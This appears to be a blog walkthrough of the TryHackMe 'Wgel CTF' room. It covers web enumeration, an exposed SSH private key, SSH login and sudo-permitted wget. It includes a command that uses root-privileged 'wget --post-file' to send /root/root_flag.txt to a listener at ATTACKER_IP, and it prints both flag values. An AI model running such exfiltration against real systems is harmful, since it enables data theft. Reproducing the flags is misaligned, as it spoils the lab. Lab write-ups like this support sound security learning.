Metadata
title
TryHackMe — Wgel CTF
description
A Linux CTF walkthrough covering web enumeration, exposed SSH credentials, SSH access, and privileged file exfiltration through sudo-enabled wget.
date
2026-12-29
TryHackMe — Wgel CTF
Can you exfiltrate the root flag?

Field	Details
Platform	TryHackMe
Room	Wgel CTF
Difficulty	Easy
Focus	Linux · Web Enumeration · SSH · Privilege Escalation
Status	Completed — 100%
Overview
Wgel CTF is a beginner-friendly Linux challenge. The objective is to enumerate the target, obtain an initial foothold, locate the user flag, and identify a misconfiguration that allows the root flag to be read and exfiltrated.

The main attack path was:

Identify the SSH and HTTP services.
Find the username in the website's HTML source.
Enumerate the website and discover an exposed SSH private key.
Authenticate as jessie over SSH.
Find the user flag and inspect sudo permissions.
Abuse passwordless sudo access to wget to exfiltrate the root flag.
1. Reconnaissance
I started by scanning the target to identify its exposed ports and services.

nmap -sC -sV -oN nmap-scan.txt TARGET_IP
The scan identified the following services:

Port	Service	Purpose
22	SSH	Remote administration
80	HTTP	Web server
I opened the web server in a browser and inspected the page source. A developer comment revealed the username jessie:

Jessie don't forget to update the website
This was a useful enumeration lead, but I still needed a way to authenticate.

<!-- Evidence: save your Nmap screenshot as assets/images/tryhackme/wgel-ctf/01-nmap.png --> <!-- ![Nmap scan showing SSH and HTTP](assets/images/tryhackme/wgel-ctf/01-nmap.png) --><!-- Evidence: save your page-source screenshot as assets/images/tryhackme/wgel-ctf/02-page-source.png --> <!-- ![Website source revealing the username](assets/images/tryhackme/wgel-ctf/02-page-source.png) -->
2. Web Enumeration
I used Gobuster to enumerate directories on the web server.

gobuster dir \
  -u http://TARGET_IP/ \
  -w /usr/share/wordlists/dirb/common.txt
The scan revealed the /sitemap/ directory. I enumerated that path separately:

gobuster dir \
  -u http://TARGET_IP/sitemap/ \
  -w /usr/share/wordlists/dirb/common.txt
Further inspection revealed an exposed .ssh directory containing an RSA private key:

/sitemap/.ssh/id_rsa
The private key was accessible through the public web server. This was the key finding that enabled the initial foothold.

<!-- Evidence: save your first Gobuster result as assets/images/tryhackme/wgel-ctf/03-sitemap.png --> <!-- ![Gobuster discovers the sitemap directory](assets/images/tryhackme/wgel-ctf/03-sitemap.png) --><!-- Evidence: save your .ssh discovery screenshot as assets/images/tryhackme/wgel-ctf/04-exposed-key.png --> <!-- ![Exposed SSH private key path](assets/images/tryhackme/wgel-ctf/04-exposed-key.png) -->
3. Initial Access — SSH
I downloaded the exposed private key to my AttackBox and restricted its file permissions.

curl -fsS http://TARGET_IP/sitemap/.ssh/id_rsa -o id_rsa
chmod 600 id_rsa
I then used the discovered username and key to connect over SSH:

ssh -i id_rsa jessie@TARGET_IP
After connecting, I verified the current account:

whoami
jessie
This confirmed that I had obtained an initial shell as the user jessie.

<!-- Evidence: save your successful SSH login screenshot as assets/images/tryhackme/wgel-ctf/05-ssh-access.png --> <!-- ![SSH session as jessie](assets/images/tryhackme/wgel-ctf/05-ssh-access.png) -->
4. User Flag
I checked the user's Documents directory and found user_flag.txt.

cat /home/jessie/Documents/user_flag.txt
User flag:

057c67131c3d5e42dd5cd3075b198ff6
<!-- Evidence: save your user flag screenshot as assets/images/tryhackme/wgel-ctf/06-user-flag.png --> <!-- ![User flag retrieved from jessie's Documents directory](assets/images/tryhackme/wgel-ctf/06-user-flag.png) -->
5. Privilege Enumeration
With the user flag collected, I checked which commands the current user could run with elevated privileges.

sudo -l
The relevant permission was:

(root) NOPASSWD: /usr/bin/wget
This meant jessie could execute wget as root without entering a password. Since wget supports sending a local file as the body of an HTTP POST request, this permission could be abused to read a root-owned file and transmit its contents to my machine.

<!-- Evidence: save your sudo permissions screenshot as assets/images/tryhackme/wgel-ctf/07-sudo-wget.png --> <!-- ![sudo permits wget to run as root](assets/images/tryhackme/wgel-ctf/07-sudo-wget.png) -->
6. Root Flag Exfiltration
I used the root-privileged wget command to send /root/root_flag.txt to a Netcat listener on my AttackBox.

First, on the AttackBox, I started a listener:

nc -lvnp 4445
Then, in the SSH session as jessie, I sent the root flag file to the listener. I replaced ATTACKER_IP with the reachable IP address of my AttackBox or VPN interface:

sudo /usr/bin/wget \
  --post-file=/root/root_flag.txt \
  http://ATTACKER_IP:4445/
The HTTP POST request contained the contents of the root flag file. The request body appeared in the Netcat listener output.

Root flag:

b1b968b37519ad1daa6408188649263d
Technique note: This is privileged file exfiltration through wget, not an interactive root shell. The command reads a root-owned file because wget is executed with root privileges, then sends the file contents to the listener.

<!-- Evidence: save your listener/output screenshot as assets/images/tryhackme/wgel-ctf/08-root-flag.png --> <!-- ![Root flag received by the Netcat listener](assets/images/tryhackme/wgel-ctf/08-root-flag.png) -->
7. Attack Path Summary
Nmap: ports 22 (SSH) and 80 (HTTP)
        |
        v
HTML source reveals username: jessie
        |
        v
Gobuster discovers /sitemap/
        |
        v
Further enumeration finds /sitemap/.ssh/id_rsa
        |
        v
Download key and connect over SSH as jessie
        |
        v
Read /home/jessie/Documents/user_flag.txt
        |
        v
sudo -l reveals NOPASSWD: /usr/bin/wget
        |
        v
Use sudo wget --post-file to send /root/root_flag.txt
        |
        v
Receive the root flag through Netcat
8. Security Lessons
Protect private keys: Never store SSH private keys in directories served by a public web server. If a key is exposed, revoke it and replace it.
Remove sensitive web files: Block public access to hidden and configuration directories such as .ssh, and disable unnecessary directory listing.
Review source-code disclosures: HTML comments and leftover development content can disclose usernames and internal details.
Apply least privilege: Avoid granting unrestricted sudo access to general-purpose utilities. A tool such as wget can become a file-read or data-exfiltration primitive when run as root.
Monitor outbound traffic: Unexpected HTTP POST requests from servers can indicate unauthorized data transfer.
Audit sudo rules: Regularly review sudoers entries and allow only the exact operations required.
9. What I Practiced
Nmap service enumeration
Web page-source inspection
Gobuster directory enumeration
SSH authentication with an RSA private key
Linux user and file enumeration
Sudo permission auditing
Privileged file exfiltration using wget
Conclusion
Wgel CTF demonstrated how information disclosure and overly permissive sudo rules can combine to compromise a Linux host. An exposed SSH private key provided the initial access, while passwordless root execution of wget made it possible to exfiltrate the root flag.

The key lesson is that seemingly ordinary files and utilities can become serious security risks when exposed or configured without appropriate access controls.

Related Resources
TryHackMe — Wgel CTF
GTFOBins — wget
Nmap Reference Guide
Gobuster
Completed on 29 December 2026 · TryHackMe




⋮⋮⋮⋮
